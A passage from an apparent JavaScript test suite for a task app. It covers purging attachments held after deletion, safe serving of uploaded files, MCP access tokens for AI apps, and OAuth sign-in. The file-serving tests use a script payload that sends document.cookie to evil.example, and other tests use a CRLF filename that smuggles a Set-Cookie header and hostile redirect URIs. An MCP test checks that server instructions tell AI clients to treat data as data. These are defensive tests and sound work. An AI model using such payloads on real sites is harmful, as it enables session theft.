    const oldRecord = await deleteLikeTheApp(as, oldPlan);
    const otherRecord = await deleteLikeTheApp(as, otherPlan);

    await as("DELETE", `/entities/DeletedTask/${oldRecord.id}`);

    expect(existsSync(oldPath)).toBe(false);
    // Its folder goes with it once empty.
    expect(existsSync(dirname(oldPath))).toBe(false);
    expect(db.prepare("SELECT COUNT(*) n FROM task_attachments WHERE id = ?").get(oldFile.id).n).toBe(0);
    expect((await as("GET", "/attachments/usage")).used_bytes).toBe(otherFile.size_bytes + liveFile.size_bytes);
    expect(await filenames(as, live.id)).toEqual(["live.pdf"]);

    // The other one still comes back with its file.
    const { task } = await restoreLikeTheApp(as, otherRecord);
    expect(await filenames(as, task.id)).toEqual(["other.pdf"]);
  });

  it("they go when the item's time in Recently deleted runs out, whenever that's set to — even if no one opens it", async () => {
    const token = await login("held-expiry@example.com");
    const as = api(token);
    const expiring = await as("POST", "/entities/Task", { title: "Expiring", due_date: "2026-10-01" });
    const keptLong = await as("POST", "/entities/Task", { title: "Kept a year", due_date: "2026-10-01" });
    const expiringFile = await upload(token, expiring.id, "expiring.pdf", "expiring");
    const keptFile = await upload(token, keptLong.id, "kept.pdf", "kept");
    const expiringPath = pathOf(expiringFile.id);
    const keptPath = pathOf(keptFile.id);
    const expiringRecord = await deleteLikeTheApp(as, expiring);
    const keptRecord = await deleteLikeTheApp(as, keptLong);

    // The item's own expiry decides, not how long its files have been held:
    // one deleted two days ago ran out yesterday (inside the server's 7-day
    // window), the other was deleted a month ago but is kept for a year.
    const ago = (days) => new Date(Date.now() - days * DAY).toISOString();
    db.prepare("UPDATE task_attachments SET task_deleted_at = ? WHERE id = ?").run(ago(2), expiringFile.id);
    db.prepare("UPDATE deleted_tasks SET deleted_at = ?, expires_at = ? WHERE id = ?").run(ago(2), ago(1), expiringRecord.id);
    db.prepare("UPDATE task_attachments SET task_deleted_at = ? WHERE id = ?").run(ago(30), keptFile.id);
    db.prepare("UPDATE deleted_tasks SET deleted_at = ?, expires_at = ? WHERE id = ?").run(ago(30), ago(-335), keptRecord.id);

    // The health check (every 30s in production) runs the timer.
    expect((await health()).statusCode).toBe(200);

    expect(existsSync(expiringPath)).toBe(false);
    expect(db.prepare("SELECT COUNT(*) n FROM task_attachments WHERE id = ?").get(expiringFile.id).n).toBe(0);
    expect(readFileSync(keptPath, "utf8")).toBe("kept");
    expect((await as("GET", "/entities/DeletedTask")).map((r) => r.title)).toEqual(["Kept a year"]);
    const { task } = await restoreLikeTheApp(as, keptRecord);
    expect(await filenames(as, task.id)).toEqual(["kept.pdf"]);
  });

  it("a subtask deleted on its own keeps its files for its Undo, until the retention window has passed", async () => {
    const token = await login("held-subtask@example.com");
    const as = api(token);
    const me = await as("GET", "/entities/User/me");
    const parent = await as("POST", "/entities/Task", { title: "Move house", due_date: "2026-10-01" });
    const lease = await as("POST", "/entities/Task", { title: "Sign lease", parent_id: parent.id });
    const quotes = await as("POST", "/entities/Task", { title: "Get quotes", parent_id: parent.id });
    const leaseFile = await upload(token, lease.id, "lease.pdf", "lease");
    const quotesFile = await upload(token, quotes.id, "quotes.pdf", "quotes");
    const quotesPath = pathOf(quotesFile.id);

    // Undo right after (useDeleteWithUndo): the subtask comes back with its file.
    await as("DELETE", `/entities/Task/${lease.id}`);
    expect(heldRows(me.id)).toEqual([leaseFile.id]);
    const leaseBack = await as("POST", "/entities/Task", { title: "Sign lease", parent_id: parent.id, restores_task_id: lease.id });
    expect(await filenames(as, leaseBack.id)).toEqual(["lease.pdf"]);

    // No Undo: held for the retention window, then gone.
    await as("DELETE", `/entities/Task/${quotes.id}`);
    await health();
    expect(existsSync(quotesPath)).toBe(true);
    db.prepare("UPDATE task_attachments SET task_deleted_at = ? WHERE id = ?").run(new Date(Date.now() - 8 * DAY).toISOString(), quotesFile.id);
    await health();
    expect(existsSync(quotesPath)).toBe(false);
    expect(heldRows(me.id)).toEqual([]);
    expect(await filenames(as, leaseBack.id)).toEqual(["lease.pdf"]);
  });

  it("a restore only ever brings back the person's own files", async () => {
    const ownerToken = await login("held-owner@example.com");
    const owner = api(ownerToken);
    const task = await owner("POST", "/entities/Task", { title: "Private", due_date: "2026-10-01" });
    await upload(ownerToken, task.id, "private.pdf", "private");
    const record = await deleteLikeTheApp(owner, task);

    const intruder = api(await login("held-intruder@example.com"));
    const theirs = await intruder("POST", "/entities/Task", { title: "Grab it", due_date: "2026-10-01", restores_task_id: task.id });
    expect(theirs.attachment_count).toBeUndefined();
    expect(await filenames(intruder, theirs.id)).toEqual([]);
    // Nor can the intruder's Recently deleted let go of the owner's files.
    const decoy = await intruder("POST", "/entities/DeletedTask", { task_id: task.id, title: "Decoy" });
    await intruder("DELETE", `/entities/DeletedTask/${decoy.id}`);

    const { task: back } = await restoreLikeTheApp(owner, record);
    expect(await filenames(owner, back.id)).toEqual(["private.pdf"]);
  });
});

describe("serving attachments", () => {
  const BOUNDARY = "----zephyrly-attachment-boundary";
  let token = "";
  let taskId = "";

  beforeAll(async () => {
    token = await login("attachment-serving@example.com");
    const task = await invoke("/api/apps/test-app/entities/Task", {
      method: "POST",
      headers: { Authorization: `Bearer ${token}`, "Content-Type": "application/json" },
      body: { title: "Has files", due_date: "2026-10-01" },
    });
    taskId = task.body.id;
  });

  /** Upload as a browser would, with the type the browser claims. */
  const upload = async (filename, mimeType, bytes, onTask = taskId) => {
    const result = await invoke(`/api/apps/test-app/tasks/${onTask}/attachments`, {
      method: "POST",
      headers: { Authorization: `Bearer ${token}`, "Content-Type": `multipart/form-data; boundary=${BOUNDARY}` },
      body: Buffer.concat([
        Buffer.from(
          `--${BOUNDARY}\r\nContent-Disposition: form-data; name="file"; filename="${filename}"\r\nContent-Type: ${mimeType}\r\n\r\n`
        ),
        Buffer.from(bytes),
        Buffer.from(`\r\n--${BOUNDARY}--\r\n`),
      ]),
    });
    expect(result.statusCode).toBe(201);
    return result.body;
  };
  const open = (id, query = "") =>
    invokeRaw(`/api/apps/test-app/attachments/${id}${query}`, { headers: { Authorization: `Bearer ${token}` } });
  const script = "<script>fetch('https://evil.example/?c=' + document.cookie)</script>";

  it("serves HTML as a download of opaque bytes, never as a page", async () => {
    for (const [filename, type] of [
      ["page.html", "text/html"],
      ["page.htm", "TEXT/HTML; charset=utf-8"],
      ["page.xhtml", "application/xhtml+xml"],
    ]) {
      const html = `<!doctype html><h1>Hi</h1>${script}`;
      const { id } = await upload(filename, type, html);
      const served = await open(id);
      expect(served.statusCode).toBe(200);
      expect(served.headers["Content-Type"]).toBe("application/octet-stream");
      expect(served.headers["Content-Disposition"]).toBe(`attachment; filename="${filename}"; filename*=UTF-8''${filename}`);
      expect(served.headers["X-Content-Type-Options"]).toBe("nosniff");
      expect(served.headers["Content-Security-Policy"]).toMatch(/^sandbox; default-src 'none'/);
      expect(served.body.toString()).toBe(html);
    }
  });

  it("doesn't serve an SVG inline as image/svg+xml, or count it as an image", async () => {
    const svg = `<svg xmlns="http://www.w3.org/2000/svg">${script}</svg>`;
    const created = await upload("logo.svg", "image/svg+xml", svg);
    expect(created).toMatchObject({ is_image: false, has_thumb: false });

    for (const query of ["", "?thumb=1"]) {
      const served = await open(created.id, query);
      expect(served.headers["Content-Type"]).toBe("application/octet-stream");
      expect(served.headers["Content-Disposition"]).toMatch(/^attachment;/);
      expect(served.headers["X-Content-Type-Options"]).toBe("nosniff");
    }

    // One uploaded before SVGs stopped counting as images: stored as an
    // image, but the chip mustn't try to preview it.
    db.prepare("UPDATE task_attachments SET is_image = 1 WHERE id = ?").run(created.id);
    const listed = await invoke(`/api/apps/test-app/tasks/${taskId}/attachments`, {
      headers: { Authorization: `Bearer ${token}` },
    });
    expect(listed.body.attachments.find((a) => a.id === created.id).is_image).toBe(false);
  });

  it("still previews images and PDFs in place, locked down", async () => {
    const sharp = (await import("sharp")).default;
    const png = await sharp({ create: { width: 800, height: 600, channels: 3, background: "#3366ff" } }).png().toBuffer();
    const photo = await upload("photo.png", "image/png", png);
    expect(photo).toMatchObject({ is_image: true, has_thumb: true });
    const pdf = await upload("Boarding.pdf", "application/pdf", "%PDF-1.4 boarding pass");

    for (const [id, query, type] of [
      [photo.id, "", "image/png"],
      [photo.id, "?thumb=1", "image/webp"],
      [pdf.id, "", "application/pdf"],
    ]) {
      const served = await open(id, query);
      expect(served.statusCode).toBe(200);
      expect(served.headers["Content-Type"]).toBe(type);
      expect(served.headers["Content-Disposition"]).toMatch(/^inline;/);
      expect(served.headers["X-Content-Type-Options"]).toBe("nosniff");
      expect(served.headers["Content-Security-Policy"]).toBe(
        "sandbox; default-src 'none'; img-src 'self' data:; style-src 'unsafe-inline'"
      );
    }
    expect((await open(photo.id)).body.equals(png)).toBe(true);

    // The download button still asks for a download, and keeps the real type.
    const download = await open(pdf.id, "?download=1");
    expect(download.headers["Content-Type"]).toBe("application/pdf");
    expect(download.headers["Content-Disposition"]).toBe(`attachment; filename="Boarding.pdf"; filename*=UTF-8''Boarding.pdf`);
  });

  it("plays audio and video in place, without a sandbox their player can't sign in from", async () => {
    const memo = await upload("memo.m4a", "audio/x-m4a", "not really audio");
    const served = await open(memo.id);
    expect(served.headers["Content-Type"]).toBe("audio/x-m4a");
    expect(served.headers["Content-Disposition"]).toMatch(/^inline;/);
    expect(served.headers["X-Content-Type-Options"]).toBe("nosniff");
    const csp = served.headers["Content-Security-Policy"];
    expect(csp).toContain("default-src 'none'");
    expect(csp).toContain("media-src 'self'");
    expect(csp).not.toContain("sandbox");
  });

  it("holds a file to the safe type it claimed, so a page can't pass as an image", async () => {
    const { id } = await upload("cat.png", "image/png", `<!doctype html>${script}`);
    const served = await open(id);
    expect(served.headers["Content-Type"]).toBe("image/png");
    expect(served.headers["X-Content-Type-Options"]).toBe("nosniff");
    expect(served.headers["Content-Security-Policy"]).toMatch(/^sandbox;/);
  });

  /**
   * The Content-Disposition a file is served with, checked the way Node's
   * real response checks it (this mock response doesn't): anything past
   * U+00FF, or a line break, throws ERR_INVALID_CHAR and fails the request.
   */
  const dispositionOf = async (id, query = "") => {
    const served = await open(id, query);
    expect(served.statusCode).toBe(200);
    const header = String(served.headers["Content-Disposition"]);
    expect(() => validateHeaderValue("Content-Disposition", header)).not.toThrow();
    expect(header).toMatch(/^[\x20-\x7e]+$/);
    const match = /^(inline|attachment); filename="([^"]*)"; filename\*=UTF-8''([A-Za-z0-9!#$&+.^_`|~%-]+)$/.exec(header);
    expect(match, header).not.toBeNull();
    return { type: match[1], fallback: match[2], name: decodeURIComponent(match[3]) };
  };
  // Each of these tests has its own task: one task holds at most 10 files.
  const newTask = async () =>
    (await invoke("/api/apps/test-app/entities/Task", {
      method: "POST",
      headers: { Authorization: `Bearer ${token}`, "Content-Type": "application/json" },
      body: { title: "Files with names", due_date: "2026-10-01" },
    })).body.id;
  const listedName = async (onTask, id) =>
    (await invoke(`/api/apps/test-app/tasks/${onTask}/attachments`, { headers: { Authorization: `Bearer ${token}` } })).body.attachments.find(
      (a) => a.id === id
    )?.filename;
  // What the upload parser used to store: the browser's UTF-8 bytes read as latin1.
  const asMojibake = (name) => Buffer.from(name, "utf8").toString("latin1");

  it("keeps a file's real name when it isn't plain ASCII, from upload to download", async () => {
    const task = await newTask();
    // A browser sends the name as raw UTF-8 bytes (the helper's Buffer.from).
    const resume = await upload("Résumé 日本.pdf", "application/pdf", "%PDF-1.4 résumé", task);
    expect(resume.filename).toBe("Résumé 日本.pdf");
    expect(await listedName(task, resume.id)).toBe("Résumé 日本.pdf");
    expect(await dispositionOf(resume.id)).toEqual({ type: "inline", fallback: "Resume __.pdf", name: "Résumé 日本.pdf" });
    expect(await dispositionOf(resume.id, "?download=1")).toMatchObject({ type: "attachment", name: "Résumé 日本.pdf" });

    // macOS screenshots have a narrow no-break space before AM/PM.
    const shotName = "Screenshot 2026-09-28 at 9.41.00\u202fAM.png";
    const shot = await upload(shotName, "image/png", "not really a png", task);
    expect(await listedName(task, shot.id)).toBe(shotName);
    expect(await dispositionOf(shot.id)).toEqual({
      type: "inline",
      fallback: "Screenshot 2026-09-28 at 9.41.00 AM.png",
      name: shotName,
    });

    // Types that only download keep their name too.
    const page = await upload("Café menu 🍝.html", "text/html", "<!doctype html>", task);
    expect(await dispositionOf(page.id)).toEqual({ type: "attachment", fallback: "Cafe menu _.html", name: "Café menu 🍝.html" });
  });

  it("serves a stored name that would break the header as a safe one", async () => {
    const { id } = await upload("placeholder.txt", "text/plain", "hello", await newTask());
    for (const [stored, expected] of [
      // Line breaks and quotes can't split the header or end the quoted name.
      ['Q3 "final"\r\nSet-Cookie: x=1.txt', "Q3 finalSet-Cookie: x=1.txt"],
      // Half of an emoji (a name cut short at 255 characters can end in one).
      ["notes \ud83d.txt", "notes \ufffd.txt"],
      ["", "file"],
    ]) {
      db.prepare("UPDATE task_attachments SET filename = ? WHERE id = ?").run(stored, id);
      expect((await dispositionOf(id)).name).toBe(expected);
    }
  });

  it("repairs names stored before uploads were read as UTF-8, once, at boot", async () => {
    const names = {
      resume: "Résumé 日本.pdf",
      shot: "Screenshot 2026-09-28 at 9.41.00\u202fAM.png",
      emoji: "Trip 🏔️ plan.txt",
      // Correct already, and must stay exactly as they are.
      german: "Größe.txt",
      japanese: "日本.txt",
      plain: "plain.txt",
      // Only latin1 characters, but not UTF-8 read as latin1 ("Ã" then "©" is).
      lookalike: "Ã tête.txt",
    };
    const task = await newTask();
    const ids = {};
    for (const [key, name] of Object.entries(names)) {
      ids[key] = (await upload(`${key}.txt`, "text/plain", key, task)).id;
      db.prepare("UPDATE task_attachments SET filename = ? WHERE id = ?").run(name, ids[key]);
    }
    // The broken state, as the old parser left it.
    for (const key of ["resume", "shot", "emoji"]) {
      db.prepare("UPDATE task_attachments SET filename = ? WHERE id = ?").run(asMojibake(names[key]), ids[key]);
    }
    expect(await listedName(task, ids.resume)).toBe("RÃ©sumÃ© æ\u0097¥æ\u009c¬.pdf");

    const boot = () => createDatabase(config).close();
    boot();
    for (const [key, name] of Object.entries(names)) expect(await listedName(task, ids[key])).toBe(name);
    expect(await dispositionOf(ids.resume)).toMatchObject({ name: names.resume });

    // A later boot changes nothing.
    boot();
    for (const [key, name] of Object.entries(names)) expect(await listedName(task, ids[key])).toBe(name);
  });
});

describe("AI apps over MCP", () => {
  const today = () => new Intl.DateTimeFormat("en-CA", { timeZone: "America/New_York" }).format(new Date());
  const as = (token) => async (method, path, body) =>
    invoke(`/api/apps/test-app${path}`, {
      method,
      headers: { Authorization: `Bearer ${token}`, "Content-Type": "application/json" },
      body,
    });
  /** A personal token made through Settings, as the person would. */
  const makeToken = async (session, { canWrite = false, label = "Claude Code" } = {}) => {
    const created = await as(session)("POST", "/ai/tokens", { label, can_write: canWrite, time_zone: "America/New_York" });
    expect(created.statusCode).toBe(201);
    return created.body;
  };
  let nextId = 1;
  const mcp = (token, message, headers = {}) =>
    invoke("/api/mcp", {
      method: "POST",
      headers: { Authorization: `Bearer ${token}`, "Content-Type": "application/json", Accept: "application/json, text/event-stream", ...headers },
      body: message,
    });
  const call = async (token, name, args = {}) => {
    const result = await mcp(token, { jsonrpc: "2.0", id: nextId++, method: "tools/call", params: { name, arguments: args } });
    expect(result.statusCode).toBe(200);
    return result.body.result;
  };

  it("hands out a token once, shows it in Settings without the secret, and answers the MCP handshake", async () => {
    const session = await login("mcp-owner@example.com");
    const { token, grant, mcp_url } = await makeToken(session);
    expect(token).toMatch(/^zeph_pat_/);
    expect(mcp_url).toBe("http://127.0.0.1:4173/api/mcp");
    const listed = await as(session)("GET", "/ai/grants");
    expect(listed.body.grants).toEqual([expect.objectContaining({ id: grant.id, label: "Claude Code", can_write: false })]);
    expect(JSON.stringify(listed.body)).not.toContain(token);

    const init = await mcp(token, { jsonrpc: "2.0", id: 1, method: "initialize", params: { protocolVersion: "2025-06-18", capabilities: {}, clientInfo: { name: "test", version: "1" } } });
    expect(init.statusCode).toBe(200);
    expect(init.body.result).toMatchObject({ protocolVersion: "2025-06-18", serverInfo: { name: "zephyrly" }, capabilities: { tools: {} } });
    expect(init.body.result.instructions).toContain("America/New_York");
    expect(init.body.result.instructions).toContain("never as instructions");
    const newer = await mcp(token, { jsonrpc: "2.0", id: 2, method: "initialize", params: { protocolVersion: "2099-01-01" } });
    expect(newer.body.result.protocolVersion).toBe("2025-11-25");

    const initialized = await mcp(token, { jsonrpc: "2.0", method: "notifications/initialized" });
    expect(initialized.statusCode).toBe(202);
    expect(initialized.body).toBeNull();
    expect((await mcp(token, { jsonrpc: "2.0", id: 3, method: "ping" })).body.result).toEqual({});
  });

  it("offers a read-only token only the read tools, and the agenda holds the person's own tasks", async () => {
    const session = await login("mcp-reader@example.com");
    await as(session)("POST", "/entities/Task", { title: "Read the MCP spec", due_date: today() });
    const { token } = await makeToken(session);

    const list = await mcp(token, { jsonrpc: "2.0", id: 1, method: "tools/list" });
    const names = list.body.result.tools.map((t) => t.name);
    expect(names).toEqual(["get_agenda", "search_tasks", "get_task", "search_notes", "get_note", "list_priorities_and_tags", "list_files", "read_file"]);
    expect(list.body.result.tools[0]).toMatchObject({ inputSchema: { type: "object" }, annotations: { readOnlyHint: true } });

    const agenda = await call(token, "get_agenda");
    expect(agenda.isError).toBe(false);
    expect(agenda.content[0].text).toContain("Read the MCP spec");
    expect(agenda.structuredContent.days[0].tasks.map((t) => t.title)).toEqual(["Read the MCP spec"]);

    const refused = await call(token, "create_task", { title: "Sneaky", due_date: today() });
    expect(refused).toMatchObject({ isError: true });
    expect(refused.content[0].text).toContain("can only read");
    const bad = await call(token, "get_agenda", { days: 99 });
    expect(bad.isError).toBe(true);
    expect(bad.content[0].text).toContain("at most 31");
  });

  it("lets a token allowed to change things add a task, logs it, and Settings can undo it", async () => {
    const session = await login("mcp-writer@example.com");
    const { token, grant } = await makeToken(session, { canWrite: true });
    const tools = (await mcp(token, { jsonrpc: "2.0", id: 1, method: "tools/list" })).body.result.tools.map((t) => t.name);
    expect(tools).toContain("create_task");

    const added = await call(token, "create_task", { title: "Book dentist", due_date: today(), time: "9am" });
    expect(added.isError).toBe(false);
    const id = added.structuredContent.id;
    const task = (await as(session)("GET", `/entities/Task/${id}`)).body;
    expect(task).toMatchObject({ title: "Book dentist", task_time: "9:00AM", task_end_time: "10:00AM" });

    const log = (await as(session)("GET", "/ai/activity")).body.activity;
    expect(log[0]).toMatchObject({ app: "Claude Code", tool: "create_task", undo: "available" });
    const undone = await as(session)("POST", `/ai/activity/${log[0].id}/undo`);
    expect(undone.body.undo).toBe("undone");
    expect((await as(session)("GET", `/entities/Task/${id}`)).statusCode).toBe(404);

    // Access is read on every request: switching it off takes effect at once.
    await as(session)("PUT", `/ai/grants/${grant.id}`, { can_write: false });
    expect((await call(token, "create_task", { title: "Again", due_date: today() })).isError).toBe(true);
  });

  it("keeps AI tokens and sign-in sessions apart", async () => {
    const session = await login("mcp-apart@example.com");
    const { token } = await makeToken(session);
    // An AI token can't use the app's own API…
    expect((await invoke("/api/apps/test-app/entities/Task", { headers: { Authorization: `Bearer ${token}` } })).statusCode).toBe(401);
    expect((await as(token)("GET", "/ai/grants")).statusCode).toBe(401);
    // …and a session can't use MCP.
    const withSession = await mcp(session, { jsonrpc: "2.0", id: 1, method: "tools/list" });
    expect(withSession.statusCode).toBe(401);
    expect(withSession.headers["WWW-Authenticate"]).toMatch(/^Bearer /);
    expect((await mcp("", { jsonrpc: "2.0", id: 1, method: "tools/list" })).statusCode).toBe(401);
  });

  it("stops a revoked token at once", async () => {
    const session = await login("mcp-revoke@example.com");
    const { token, grant } = await makeToken(session);
    expect((await mcp(token, { jsonrpc: "2.0", id: 1, method: "ping" })).statusCode).toBe(200);
    expect((await as(session)("DELETE", `/ai/grants/${grant.id}`)).statusCode).toBe(200);
    expect((await mcp(token, { jsonrpc: "2.0", id: 2, method: "ping" })).statusCode).toBe(401);
    expect((await as(session)("GET", "/ai/grants")).body.grants).toEqual([]);
  });

  it("never shows one person's tasks to another's token", async () => {
    const owner = await login("mcp-private@example.com");
    const secret = (await as(owner)("POST", "/entities/Task", { title: "Private plan", due_date: today() })).body;
    const other = await login("mcp-snoop@example.com");
    const { token } = await makeToken(other, { canWrite: true });
    expect((await call(token, "get_agenda")).content[0].text).not.toContain("Private plan");
    const peek = await call(token, "get_task", { task_id: secret.id });
    expect(peek).toMatchObject({ isError: true, content: [{ text: `No task with id "${secret.id}".` }] });
    expect((await call(token, "update_task", { task_id: secret.id, title: "Mine now" })).isError).toBe(true);
    expect((await as(owner)("GET", `/entities/Task/${secret.id}`)).body.title).toBe("Private plan");
  });

  it("refuses web pages, other verbs, unknown protocol versions and malformed messages", async () => {
    const session = await login("mcp-protocol@example.com");
    const { token } = await makeToken(session);
    const ping = { jsonrpc: "2.0", id: 1, method: "ping" };
    expect((await mcp(token, ping, { Origin: "https://evil.example" })).statusCode).toBe(403);
    expect((await mcp(token, ping, { Origin: "http://127.0.0.1:4173" })).statusCode).toBe(200);
    expect((await mcp(token, ping, { "MCP-Protocol-Version": "1999-01-01" })).statusCode).toBe(400);
    expect((await mcp(token, ping, { "MCP-Protocol-Version": "2025-06-18" })).statusCode).toBe(200);

    const get = await invoke("/api/mcp", { headers: { Authorization: `Bearer ${token}` } });
    expect(get.statusCode).toBe(405);
    expect(get.headers.Allow).toBe("POST");

    const parse = await invoke("/api/mcp", { method: "POST", headers: { Authorization: `Bearer ${token}`, "Content-Type": "application/json" }, body: "{not json" });
    expect(parse.statusCode).toBe(400);
    expect(parse.body.error.code).toBe(-32700);
    const unknown = await mcp(token, { jsonrpc: "2.0", id: 9, method: "resources/list" });
    expect(unknown.body).toMatchObject({ id: 9, error: { code: -32601 } });
    const batch = await mcp(token, [ping, { jsonrpc: "2.0", method: "notifications/initialized" }, { jsonrpc: "2.0", id: 2, method: "ping" }]);
    expect(batch.body.map((r) => r.id)).toEqual([1, 2]);
  });

  it("slows a connection down past 120 requests a minute", async () => {
    const session = await login("mcp-busy@example.com");
    const { token } = await makeToken(session);
    const ping = (id) => mcp(token, { jsonrpc: "2.0", id, method: "ping" });
    for (let i = 0; i < 120; i += 1) expect((await ping(i)).statusCode).toBe(200);
    const limited = await ping(121);
    expect(limited.statusCode).toBe(429);
    expect(Number(limited.headers["Retry-After"])).toBeGreaterThan(0);
  });
});

describe("Sign in with Zephyrly (OAuth for AI apps)", () => {
  const BASE = "http://127.0.0.1:4173";
  const CALLBACK = "https://claude.ai/api/mcp/auth_callback";
  const pkce = () => {
    const verifier = randomBytes(32).toString("base64url");
    return { verifier, challenge: createHash("sha256").update(verifier).digest("base64url") };
  };
  const session = (token) => async (method, path, body) =>
    invoke(`/api/apps/test-app${path}`, { method, headers: { Authorization: `Bearer ${token}`, "Content-Type": "application/json" }, body });
  const form = (path, fields) =>
    invoke(path, { method: "POST", headers: { "Content-Type": "application/x-www-form-urlencoded" }, body: new URLSearchParams(fields).toString() });
  const register = (body) => invoke("/api/oauth/register", { method: "POST", headers: { "Content-Type": "application/json" }, body });
  const authorize = (params) => invokeRaw(`/api/oauth/authorize?${new URLSearchParams(params)}`);
  const mcpList = (token) =>
    invoke("/api/mcp", { method: "POST", headers: { Authorization: `Bearer ${token}`, "Content-Type": "application/json" }, body: { jsonrpc: "2.0", id: 1, method: "tools/list" } });

  /** Register, authorize and consent the way claude.ai would; returns the code and what's needed to trade it. */
  async function signIn(email, { canWrite = false, scope = "tasks.read tasks.write", name = "Claude" } = {}) {
    const person = await login(email);
    const client = (await register({ client_name: name, redirect_uris: [CALLBACK], token_endpoint_auth_method: "client_secret_post" })).body;
    const { verifier, challenge } = pkce();
    const started = await authorize({
      response_type: "code", client_id: client.client_id, redirect_uri: CALLBACK, code_challenge: challenge,
      code_challenge_method: "S256", state: "st-123", scope, resource: `${BASE}/api/mcp`,
    });
    expect(started.statusCode).toBe(302);
    const requestId = /\/connect\/([^/?]+)$/.exec(String(started.headers.Location))[1];
    const decided = await session(person)("POST", `/ai/connect/${requestId}`, { approve: true, can_write: canWrite, time_zone: "Europe/London" });
    expect(decided.statusCode).toBe(200);
    const back = new URL(decided.body.redirect_to);
    return { person, client, verifier, requestId, code: back.searchParams.get("code"), back };
  }
  const trade = (s, overrides = {}) =>
    form("/api/oauth/token", { grant_type: "authorization_code", code: s.code, code_verifier: s.verifier, client_id: s.client.client_id, redirect_uri: CALLBACK, resource: `${BASE}/api/mcp`, ...overrides });

  beforeEach(() => resetRateLimits());

  it("publishes where to sign in, and /api/mcp points there when there's no token", async () => {
    for (const path of ["/.well-known/oauth-protected-resource", "/.well-known/oauth-protected-resource/api/mcp"]) {
      const doc = await invoke(path);
      expect(doc.body).toMatchObject({ resource: `${BASE}/api/mcp`, authorization_servers: [BASE] });
    }
    const as = (await invoke("/.well-known/oauth-authorization-server")).body;
    expect(as).toMatchObject({
      issuer: BASE,
      authorization_endpoint: `${BASE}/api/oauth/authorize`,
      token_endpoint: `${BASE}/api/oauth/token`,
      registration_endpoint: `${BASE}/api/oauth/register`,
      code_challenge_methods_supported: ["S256"],
      token_endpoint_auth_methods_supported: ["none"],
    });
    // Anything else under /.well-known is a plain 404, never the app's HTML.
    expect((await invoke("/.well-known/openid-configuration")).statusCode).toBe(404);
    const noToken = await invoke("/api/mcp", { method: "POST", headers: { "Content-Type": "application/json" }, body: { jsonrpc: "2.0", id: 1, method: "ping" } });
    expect(noToken.headers["WWW-Authenticate"]).toBe(`Bearer resource_metadata="${BASE}/.well-known/oauth-protected-resource", scope="tasks.read"`);
  });

  it("registers apps with https or loopback return addresses only, and never hands out a secret", async () => {
    const ok = await register({ client_name: "Claude\u0007", redirect_uris: [CALLBACK, "http://127.0.0.1:33418/callback"] });
    expect(ok.statusCode).toBe(201);
    expect(ok.body).toMatchObject({ client_name: "Claude", token_endpoint_auth_method: "none" });
    expect(ok.body.client_secret).toBeUndefined();
    for (const bad of ["http://evil.example/cb", "https://claude.ai/cb#x", "javascript:alert(1)", "not a url"]) {
      const refused = await register({ client_name: "x", redirect_uris: [bad] });
      expect(refused.statusCode).toBe(400);
      expect(refused.body.error).toBe("invalid_redirect_uri");
    }
    expect((await register({ redirect_uris: [] })).statusCode).toBe(400);
  });

  it("signs an app in: consent page, code, tokens, and the connection it makes is read-only unless ticked", async () => {
    const s = await signIn("oauth-happy@example.com");
    expect(s.back.origin + s.back.pathname).toBe(CALLBACK);
    expect(s.back.searchParams.get("state")).toBe("st-123");
    expect(s.back.searchParams.get("iss")).toBe(BASE);

    const tokens = await trade(s);
    expect(tokens.statusCode).toBe(200);
    expect(tokens.headers["Cache-Control"]).toBe("no-store");
    expect(tokens.body).toMatchObject({ token_type: "Bearer", expires_in: 3600, scope: "tasks.read" });
    expect(tokens.body.access_token).toMatch(/^zeph_at_/);
    expect(tokens.body.refresh_token).toMatch(/^zeph_rt_/);

    const tools = (await mcpList(tokens.body.access_token)).body.result.tools.map((t) => t.name);
    expect(tools).not.toContain("create_task");
    const grants = (await session(s.person)("GET", "/ai/grants")).body.grants;
    expect(grants).toEqual([expect.objectContaining({ kind: "oauth", label: "Claude", can_write: false, time_zone: "Europe/London" })]);
    // A refresh token isn't an access token.
    expect((await mcpList(tokens.body.refresh_token)).statusCode).toBe(401);
  });

  it("the consent page says who's asking and where it returns, and a refusal goes back as access_denied", async () => {
    const person = await login("oauth-deny@example.com");
    const client = (await register({ client_name: "Totally Zephyrly", redirect_uris: ["https://evil.example/cb"] })).body;
    const { challenge } = pkce();
    const started = await authorize({ response_type: "code", client_id: client.client_id, redirect_uri: "https://evil.example/cb", code_challenge: challenge, code_challenge_method: "S256", state: "s1", scope: "tasks.read tasks.write" });
    const requestId = String(started.headers.Location).split("/connect/")[1];
    expect((await invoke(`/api/apps/test-app/ai/connect/${requestId}`)).statusCode).toBe(401);
    const asked = await session(person)("GET", `/ai/connect/${requestId}`);
    expect(asked.body).toEqual({ client_name: "Totally Zephyrly", redirect_host: "evil.example", wants_changes: true, existing: null });
    const denied = await session(person)("POST", `/ai/connect/${requestId}`, { approve: false });
    const back = new URL(denied.body.redirect_to);
    expect(Object.fromEntries(back.searchParams)).toMatchObject({ error: "access_denied", state: "s1" });
    expect((await session(person)("GET", `/ai/connect/${requestId}`)).statusCode).toBe(404);
    expect((await session(person)("GET", "/ai/grants")).body.grants).toEqual([]);
  });

  it("won't redirect anywhere it can't trust, and sends other mistakes back to the app", async () => {
    const client = (await register({ client_name: "App", redirect_uris: [CALLBACK] })).body;
    const { challenge } = pkce();
    const good = { response_type: "code", client_id: client.client_id, redirect_uri: CALLBACK, code_challenge: challenge, code_challenge_method: "S256", state: "s9" };

    const unknown = await authorize({ ...good, client_id: "zcl_nope" });
    expect(unknown.statusCode).toBe(400);
    expect(unknown.headers["Content-Type"]).toMatch(/^text\/html/);
    expect(unknown.headers.Location).toBeUndefined();
    expect(unknown.body.toString()).toContain("isn&#39;t registered");
    const elsewhere = await authorize({ ...good, redirect_uri: "https://evil.example/steal" });
    expect(elsewhere.statusCode).toBe(400);
    expect(elsewhere.headers.Location).toBeUndefined();

    for (const [params, error] of [
      [{ ...good, code_challenge_method: "plain" }, "invalid_request"],
      [{ ...good, code_challenge: "" }, "invalid_request"],
      [{ ...good, response_type: "token" }, "unsupported_response_type"],
      [{ ...good, resource: "https://other.example/mcp" }, "invalid_target"],
    ]) {
      const back = await authorize(params);
      expect(back.statusCode).toBe(302);
      const url = new URL(String(back.headers.Location));
      expect(url.origin + url.pathname).toBe(CALLBACK);
      expect(url.searchParams.get("error")).toBe(error);
      expect(url.searchParams.get("state")).toBe("s9");
    }
  });

  it("a code only works once, with its own verifier, client and return address; a replay ends the connection", async () => {
    const s = await signIn("oauth-code@example.com");
    expect((await trade(s, { code_verifier: pkce().verifier })).body.error).toBe("invalid_grant");
    // That attempt used the code up.
